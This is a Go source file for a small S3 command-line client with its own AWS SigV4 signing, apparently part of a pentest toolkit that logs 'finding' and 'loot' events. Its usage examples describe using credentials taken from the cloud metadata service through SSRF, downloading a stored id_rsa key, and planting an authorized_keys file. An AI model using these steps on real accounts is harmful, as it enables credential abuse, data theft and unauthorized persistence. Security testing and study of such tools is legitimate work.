package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/xml"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"sort"
	"strings"
	"time"
)

const version = "1.0"

type cred struct {
	key, secret, token, region, service string
}

func hmacSHA256(key []byte, data string) []byte {
	h := hmac.New(sha256.New, key)
	h.Write([]byte(data))
	return h.Sum(nil)
}

func sha256hex(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func sign(req *http.Request, payload []byte, c cred) {
	now := time.Now().UTC()
	amzDate := now.Format("20060102T150405Z")
	dateStamp := now.Format("20060102")
	payloadHash := sha256hex(payload)

	req.Header.Set("x-amz-date", amzDate)
	req.Header.Set("x-amz-content-sha256", payloadHash)
	if c.token != "" {
		req.Header.Set("x-amz-security-token", c.token)
	}
	req.Header.Set("host", req.URL.Host)

	var names []string
	vals := map[string]string{}
	for k, v := range req.Header {
		lk := strings.ToLower(k)
		if lk == "authorization" || lk == "content-length" || lk == "user-agent" {
			continue
		}
		names = append(names, lk)
		vals[lk] = strings.TrimSpace(strings.Join(v, ","))
	}
	if _, ok := vals["host"]; !ok {
		names = append(names, "host")
		vals["host"] = req.URL.Host
	}
	sort.Strings(names)
	var ch strings.Builder
	for _, n := range names {
		ch.WriteString(n + ":" + vals[n] + "\n")
	}
	signed := strings.Join(names, ";")

	canonicalURI := escapePath(req.URL.Path)
	if canonicalURI == "" {
		canonicalURI = "/"
	}
	canonicalQuery := canonicalizeQuery(req.URL.RawQuery)

	canonicalReq := strings.Join([]string{
		req.Method, canonicalURI, canonicalQuery, ch.String(), signed, payloadHash,
	}, "\n")

	scope := dateStamp + "/" + c.region + "/" + c.service + "/aws4_request"
	stringToSign := strings.Join([]string{
		"AWS4-HMAC-SHA256", amzDate, scope, sha256hex([]byte(canonicalReq)),
	}, "\n")

	k := hmacSHA256([]byte("AWS4"+c.secret), dateStamp)
	k = hmacSHA256(k, c.region)
	k = hmacSHA256(k, c.service)
	k = hmacSHA256(k, "aws4_request")
	sig := hex.EncodeToString(hmacSHA256(k, stringToSign))

	req.Header.Set("Authorization", fmt.Sprintf(
		"AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s",
		c.key, scope, signed, sig))
}

func escapePath(p string) string {
	segs := strings.Split(p, "/")
	for i, s := range segs {
		segs[i] = strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
	}
	return strings.Join(segs, "/")
}

func canonicalizeQuery(raw string) string {
	if raw == "" {
		return ""
	}
	vs, _ := url.ParseQuery(raw)
	var keys []string
	for k := range vs {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var parts []string
	for _, k := range keys {
		vals := vs[k]
		sort.Strings(vals)
		for _, v := range vals {
			parts = append(parts, url.QueryEscape(k)+"="+url.QueryEscape(v))
		}
	}
	return strings.Join(parts, "&")
}

var httpClient = &http.Client{Timeout: 60 * time.Second}

func do(method, rawurl string, body []byte, c cred, extra map[string]string) (*http.Response, []byte, error) {
	req, err := http.NewRequest(method, rawurl, bytes.NewReader(body))
	if err != nil {
		return nil, nil, err
	}
	for k, v := range extra {
		req.Header.Set(k, v)
	}
	sign(req, body, c)
	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, nil, err
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(resp.Body)
	return resp, out, nil
}

type listAllBuckets struct {
	Buckets []struct {
		Name         string `xml:"Name"`
		CreationDate string `xml:"CreationDate"`
	} `xml:"Buckets>Bucket"`
	Owner struct {
		DisplayName string `xml:"DisplayName"`
		ID          string `xml:"ID"`
	} `xml:"Owner"`
}

type listObjects struct {
	IsTruncated           bool   `xml:"IsTruncated"`
	NextContinuationToken string `xml:"NextContinuationToken"`
	Contents              []struct {
		Key          string `xml:"Key"`
		Size         int64  `xml:"Size"`
		LastModified string `xml:"LastModified"`
	} `xml:"Contents"`
	CommonPrefixes []struct {
		Prefix string `xml:"Prefix"`
	} `xml:"CommonPrefixes"`
}

func main() {
	var (
		endpoint  = flag.String("endpoint", "", "endpoint alternativo (MinIO/Ceph): http://127.0.0.1:9000")
		region    = flag.String("region", env("AWS_DEFAULT_REGION", "us-east-1"), "região")
		key       = flag.String("key", os.Getenv("AWS_ACCESS_KEY_ID"), "access key id")
		secret    = flag.String("secret", os.Getenv("AWS_SECRET_ACCESS_KEY"), "secret access key")
		token     = flag.String("token", os.Getenv("AWS_SESSION_TOKEN"), "session token (credencial temporária)")
		out       = flag.String("o", "", "get: grava neste arquivo (padrão: stdout)")
		file      = flag.String("f", "", "put: envia este arquivo")
		prefix    = flag.String("prefix", "", "ls: prefixo")
		delimiter = flag.String("delimiter", "", "ls: delimitador (ex.: / para listar como pastas)")
		verbose   = flag.Bool("v", false, "mostra a resposta HTTP crua em caso de erro")
		_         = func() bool {
			flag.BoolVar(&jsonOut, "json", false, "NDJSON em stdout (ver ../EVENTOS.md)")
			return true
		}()
	)
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	defer jsonEnd(true, "")

	args := flag.Args()
	if len(args) == 0 {
		usage()
		os.Exit(2)
	}
	if *key == "" || *secret == "" {
		fmt.Fprintln(os.Stderr, "s3cli: faltam credenciais (-key/-secret ou AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY)")
		jsonEnd(false, "faltam credenciais")
		os.Exit(2)
	}
	c := cred{key: *key, secret: *secret, token: *token, region: *region, service: "s3"}

	base := func(bucket string) string {
		if *endpoint != "" {
			e := strings.TrimRight(*endpoint, "/")
			if bucket == "" {
				return e
			}
			return e + "/" + bucket
		}
		if bucket == "" {
			return "https://s3." + *region + ".amazonaws.com"
		}
		return "https://" + bucket + ".s3." + *region + ".amazonaws.com"
	}

	switch args[0] {
	case "ls":
		if len(args) == 1 {
			resp, body, err := do("GET", base("")+"/", nil, c, nil)
			check(err)
			if resp.StatusCode != 200 {
				fail(resp, body, *verbose)
			}
			var r listAllBuckets
			if err := xml.Unmarshal(body, &r); err != nil {
				if !jsonOut {
					fmt.Print(string(body))
				}
				return
			}
			var nomes []string
			for _, b := range r.Buckets {
				nomes = append(nomes, b.Name)
				if !jsonOut {
					fmt.Printf("%s  %s\n", b.CreationDate, b.Name)
				}
			}
			if !jsonOut {
				fmt.Printf("# owner: %s (%s)\n", r.Owner.DisplayName, r.Owner.ID)
			}
			emit("finding", ev{"ftype": "s3-buckets-listados", "sev": "high",
				"title":  fmt.Sprintf("a credencial lista %d bucket(s) da conta", len(nomes)),
				"detail": "owner " + r.Owner.DisplayName + ": " + strings.Join(nomes, ", "),
				"alvo":   *key})
			return
		}
		bucket, keyPrefix := splitTarget(args[1])
		if keyPrefix != "" && *prefix == "" {
			*prefix = keyPrefix
		}
		cont := ""
		listados := 0
		for {
			u := base(bucket) + "/?list-type=2"
			if *prefix != "" {
				u += "&prefix=" + url.QueryEscape(*prefix)
			}
			if *delimiter != "" {
				u += "&delimiter=" + url.QueryEscape(*delimiter)
			}
			if cont != "" {
				u += "&continuation-token=" + url.QueryEscape(cont)
			}
			resp, body, err := do("GET", u, nil, c, nil)
			check(err)
			if resp.StatusCode != 200 {
				fail(resp, body, *verbose)
			}
			var r listObjects
			if err := xml.Unmarshal(body, &r); err != nil {
				if !jsonOut {
					fmt.Print(string(body))
				}
				return
			}
			for _, p := range r.CommonPrefixes {
				if !jsonOut {
					fmt.Printf("%12s  %s\n", "PRE", p.Prefix)
				}
			}
			for _, o := range r.Contents {
				if !jsonOut {
					fmt.Printf("%12d  %s  %s\n", o.Size, o.LastModified, o.Key)
				}
				if listados < 500 {
					emit("loot", ev{"path": bucket + "/" + o.Key, "bytes": o.Size})
				}
				listados++
			}
			if !r.IsTruncated || r.NextContinuationToken == "" {
				if listados > 0 {
					emit("finding", ev{"ftype": "s3-objetos-listados", "sev": "high",
						"title": fmt.Sprintf("bucket %s legível: %d objeto(s)", bucket, listados),
						"alvo":  bucket})
				}
				return
			}
			cont = r.NextContinuationToken
		}

	case "get":
		if len(args) < 2 {
			usage()
			os.Exit(2)
		}
		bucket, k := splitTarget(args[1])
		resp, body, err := do("GET", base(bucket)+"/"+k, nil, c, nil)
		check(err)
		if resp.StatusCode != 200 {
			fail(resp, body, *verbose)
		}
		amostra := string(body)
		if len(amostra) > 400 {
			amostra = amostra[:400]
		}
		if *out != "" {
			check(os.WriteFile(*out, body, 0600))
			fmt.Fprintf(os.Stderr, "gravado %d bytes em %s\n", len(body), *out)
			emit("loot", ev{"path": *out, "key": bucket + "/" + k, "bytes": len(body), "preview": amostra})
		} else if jsonOut {
			emit("loot", ev{"key": bucket + "/" + k, "bytes": len(body), "preview": amostra})
		} else {
			os.Stdout.Write(body)
		}

	case "put":
		if len(args) < 2 || *file == "" {
			usage()
			os.Exit(2)
		}
		bucket, k := splitTarget(args[1])
		data, err := os.ReadFile(*file)
		check(err)
		resp, body, err := do("PUT", base(bucket)+"/"+k, data, c, nil)
		check(err)
		if resp.StatusCode/100 != 2 {
			fail(resp, body, *verbose)
		}
		fmt.Fprintf(os.Stderr, "enviado %d bytes para %s/%s (%d)\n", len(data), bucket, k, resp.StatusCode)
		emit("log", ev{"msg": fmt.Sprintf("enviado %d bytes para %s/%s", len(data), bucket, k), "lvl": "info"})

	case "whoami":
		c.service = "sts"
		u := "https://sts." + *region + ".amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15"
		resp, body, err := do("GET", u, nil, c, nil)
		check(err)
		if resp.StatusCode != 200 {
			fail(resp, body, *verbose)
		}
		if !jsonOut {
			fmt.Print(string(body))
		}
		var id struct {
			Arn     string `xml:"GetCallerIdentityResult>Arn"`
			Account string `xml:"GetCallerIdentityResult>Account"`
			UserID  string `xml:"GetCallerIdentityResult>UserId"`
		}
		if xml.Unmarshal(body, &id) == nil && id.Arn != "" {
			emit("finding", ev{"ftype": "aws-credencial-viva", "sev": "crit",
				"title":  "credencial AWS viva: " + id.Arn,
				"detail": "sts:GetCallerIdentity respondeu: conta " + id.Account + ", usuário " + id.UserID,
				"alvo":   *key})
		}

	default:
		usage()
		os.Exit(2)
	}
}

func splitTarget(t string) (bucket, key string) {
	t = strings.TrimPrefix(t, "s3://")
	i := strings.Index(t, "/")
	if i == -1 {
		return t, ""
	}
	return t[:i], t[i+1:]
}

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func check(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, "s3cli:", err)
		jsonEnd(false, err.Error())
		os.Exit(1)
	}
}

func fail(resp *http.Response, body []byte, verbose bool) {
	fmt.Fprintf(os.Stderr, "s3cli: HTTP %s\n", resp.Status)
	jsonEnd(false, "HTTP "+resp.Status)
	if verbose || len(body) < 4096 {
		fmt.Fprintln(os.Stderr, string(body))
	}
	os.Exit(1)
}

func usage() {
	fmt.Fprintf(os.Stderr, `s3cli %s — cliente S3 com assinatura AWS SigV4 (substitui awscli/boto3/mc)

USO
  s3cli [opções] ls                       lista os buckets da conta
  s3cli [opções] ls <bucket>[/prefixo]    lista objetos
  s3cli [opções] get <bucket>/<chave>     baixa um objeto (stdout ou -o)
  s3cli [opções] put <bucket>/<chave> -f <arquivo>   envia um objeto
  s3cli [opções] whoami                   sts:GetCallerIdentity

CREDENCIAIS
  -key / -secret / -token, ou as variáveis AWS_ACCESS_KEY_ID,
  AWS_SECRET_ACCESS_KEY e AWS_SESSION_TOKEN (credencial temporária de IMDS).

OPÇÕES
`, version)
	flag.PrintDefaults()
	fmt.Fprint(os.Stderr, `
EXEMPLOS
  # credenciais temporárias colhidas do IMDS via SSRF
  export AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
  s3cli ls
  s3cli ls meu-bucket/backups/ -delimiter /
  s3cli get meu-bucket/backups/id_rsa -o loot/id_rsa

  # MinIO local (path-style), credencial estática
  s3cli -endpoint http://127.0.0.1:9000 -key minioadmin -secret minioadmin ls
  s3cli -endpoint http://127.0.0.1:9000 -key K -secret S put keys/authorized_keys -f id.pub
`)
}
